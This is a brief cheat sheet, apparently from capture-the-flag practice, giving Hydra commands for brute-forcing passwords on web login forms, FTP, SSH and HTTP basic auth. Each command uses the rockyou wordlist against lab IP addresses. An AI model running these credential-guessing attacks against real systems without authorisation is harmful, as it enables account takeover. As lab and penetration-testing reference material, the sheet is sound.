## CheatSheet
https://github.com/A1vinSmith/Hydra-Cheatsheet

### http-post-form
`hydra -l molly -P /usr/share/wordlists/rockyou.txt 10.10.211.198 http-post-form "/login:username=^USER^&password=^PASS^:F=incorrect" -V`

### ftp
`hydra -t 4 -l dale -P /usr/share/wordlists/rockyou.txt -vV 10.10.10.6 ftp`
`-t 4` 4 Number of parallel connections per target

### ssh
`hydra -l molly -P /usr/share/wordlists/rockyou.txt 10.10.211.198 ssh -V `

### popup box
`hydra -l bob -P ..rockyou.txt 10.10.104.245 http-get /protected`

The trick here is to separately set the IP and PATH

### Others
If it's not working, try ZAP and Burp